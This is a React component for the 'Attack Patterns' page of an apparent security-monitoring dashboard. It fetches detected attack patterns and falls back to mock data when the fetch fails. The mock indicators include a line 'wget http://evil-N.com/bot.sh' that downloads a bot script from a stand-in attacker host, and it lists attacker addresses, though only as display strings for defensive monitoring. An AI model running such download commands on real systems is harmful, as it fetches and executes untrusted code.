import React, { useState, useEffect } from 'react';
import { Zap, Filter, AlertTriangle, Lock, Terminal, Users } from 'lucide-react';
import { getPatterns } from '../api';

function Patterns() {
  const [patterns, setPatterns] = useState([]);
  const [loading, setLoading] = useState(true);
  const [selectedType, setSelectedType] = useState('');

  useEffect(() => {
    fetchPatterns();
  }, [selectedType]);

  const fetchPatterns = async () => {
    try {
      const data = await getPatterns(selectedType || null, 50);
      setPatterns(data.patterns || []);
      setLoading(false);
    } catch (err) {
      console.error('Error fetching patterns:', err);
      // Mock data
      setPatterns(generateMockPatterns());
      setLoading(false);
    }
  };

  const generateMockPatterns = () => {
    const types = ['brute_force', 'credential_stuffing', 'suspicious_command', 'reconnaissance'];
    const descriptions = [
      'Brute-force attack detected from multiple IPs',
      'Credential stuffing using common password lists',
      'Suspicious wget/curl commands executed',
      'System reconnaissance commands detected',
      'Data exfiltration attempt identified'
    ];

    return Array.from({ length: 20 }, (_, i) => ({
      id: `pattern-${i}`,
      pattern_type: types[i % types.length],
      description: descriptions[i % descriptions.length],
      indicators: [
        `192.168.${i}.${Math.floor(Math.random() * 255)}`,
        `attacker-${i}@malicious.com`,
        `wget http://evil-${i}.com/bot.sh`
      ],
      attack_count: Math.floor(Math.random() * 500) + 10,
      first_seen: new Date(Date.now() - Math.random() * 7 * 24 * 60 * 60 * 1000).toISOString(),
      risk_level: ['low', 'medium', 'high', 'critical'][Math.floor(Math.random() * 4)]
    }));
  };

  const getTypeIcon = (type) => {
    switch(type) {
      case 'brute_force': return <Lock className="w-5 h-5" />;
      case 'credential_stuffing': return <Users className="w-5 h-5" />;
      case 'suspicious_command': return <Terminal className="w-5 h-5" />;
      default: return <AlertTriangle className="w-5 h-5" />;
    }
  };

  const getRiskBadge = (level) => {
    const badges = {
      critical: 'badge-critical',
      high: 'badge-high',
      medium: 'badge-medium',
      low: 'badge-low'
    };
    return badges[level] || 'badge-low';
  };

  const formatDate = (date) => {
    if (!date) return 'N/A';
    return new Date(date).toLocaleString();
  };

  return (
    <div className="space-y-6">
      {/* Header */}
      <div className="flex items-center justify-between">
        <h1 className="text-2xl font-bold text-white flex items-center">
          <Zap className="w-6 h-6 mr-3 text-cyber-yellow" />
          Attack Patterns
        </h1>
        
        {/* Type Filter */}
        <div className="flex items-center space-x-2">
          <Filter className="w-4 h-4 text-gray-400" />
          <select
            value={selectedType}
            onChange={(e) => setSelectedType(e.target.value)}
            className="bg-cyber-gray border border-cyber-blue/30 rounded px-3 py-2 text-white"
          >
            <option value="">All Pattern Types</option>
            <option value="brute_force">Brute Force</option>
            <option value="credential_stuffing">Credential Stuffing</option>
            <option value="suspicious_command">Suspicious Commands</option>
            <option value="reconnaissance">Reconnaissance</option>
          </select>
        </div>
      </div>

      {/* Stats */}
      <div className="grid grid-cols-4 gap-4">
        <div className="cyber-card p-4 text-center border-l-4 border-cyber-red">
          <div className="text-2xl font-bold text-white">
            {patterns.filter(p => p.risk_level === 'critical').length}
          </div>
          <div className="text-gray-400 text-sm">Critical</div>
        </div>
        <div className="cyber-card p-4 text-center border-l-4 border-orange-500">
          <div className="text-2xl font-bold text-white">
            {patterns.filter(p => p.risk_level === 'high').length}
          </div>
          <div className="text-gray-400 text-sm">High</div>
        </div>
        <div className="cyber-card p-4 text-center border-l-4 border-cyber-yellow">
          <div className="text-2xl font-bold text-white">
            {patterns.filter(p => p.risk_level === 'medium').length}
          </div>
          <div className="text-gray-400 text-sm">Medium</div>
        </div>
        <div className="cyber-card p-4 text-center border-l-4 border-cyber-green">
          <div className="text-2xl font-bold text-white">
            {patterns.filter(p => p.risk_level === 'low').length}
          </div>
          <div className="text-gray-400 text-sm">Low</div>
        </div>
      </div>

      {/* Patterns List */}
      <div className="space-y-4">
        {loading ? (
          <div className="cyber-card p-8 text-center text-gray-400">
            Loading patterns...
          </div>
        ) : (
          patterns.map((pattern, idx) => (
            <div key={pattern.id || idx} className="cyber-card p-6 hover:border-cyber-blue/50 transition-colors">
              <div className="flex items-start justify-between">
                <div className="flex items-start space-x-4">
                  <div className={`p-3 rounded-lg ${
                    pattern.risk_level === 'critical' ? 'bg-cyber-red/20 text-cyber-red' :
                    pattern.risk_level === 'high' ? 'bg-orange-500/20 text-orange-500' :
                    pattern.risk_level === 'medium' ? 'bg-cyber-yellow/20 text-cyber-yellow' :
                    'bg-cyber-green/20 text-cyber-green'
                  }`}>
                    {getTypeIcon(pattern.pattern_type)}
                  </div>
                  
                  <div>
                    <div className="flex items-center space-x-2">
                      <h3 className="text-lg font-semibold text-white">
                        {pattern.pattern_type?.replace('_', ' ').toUpperCase()}
                      </h3>
                      <span className={`badge ${getRiskBadge(pattern.risk_level)}`}>
                        {pattern.risk_level?.toUpperCase()}
                      </span>
                    </div>
                    
                    <p className="text-gray-400 mt-1">{pattern.description}</p>
                    
                    <div className="flex items-center space-x-4 mt-3 text-sm">
                      <span className="text-cyber-blue">
                        {pattern.attack_count} attacks
                      </span>
                      <span className="text-gray-500">
                        First seen: {formatDate(pattern.first_seen)}
                      </span>
                    </div>

                    {/* Indicators */}
                    {pattern.indicators?.length > 0 && (
                      <div className="mt-3">
                        <span className="text-gray-500 text-sm">Indicators:</span>
                        <div className="flex flex-wrap gap-2 mt-1">
                          {pattern.indicators.slice(0, 5).map((ind, i) => (
                            <code 
                              key={i}
                              className="px-2 py-1 bg-black/30 rounded text-xs text-cyber-green"
                            >
                              {ind.length > 40 ? ind.slice(0, 40) + '...' : ind}
                            </code>
                          ))}
                          {pattern.indicators.length > 5 && (
                            <span className="text-gray-500 text-xs">
                              +{pattern.indicators.length - 5} more
                            </span>
                          )}
                        </div>
                      </div>
                    )}
                  </div>
                </div>
              </div>
            </div>
          ))
        )}

        {patterns.length === 0 && !loading && (
          <div className="cyber-card p-8 text-center text-gray-400">
            No patterns detected
          </div>
        )}
      </div>
    </div>
  );
}

export default Patterns;
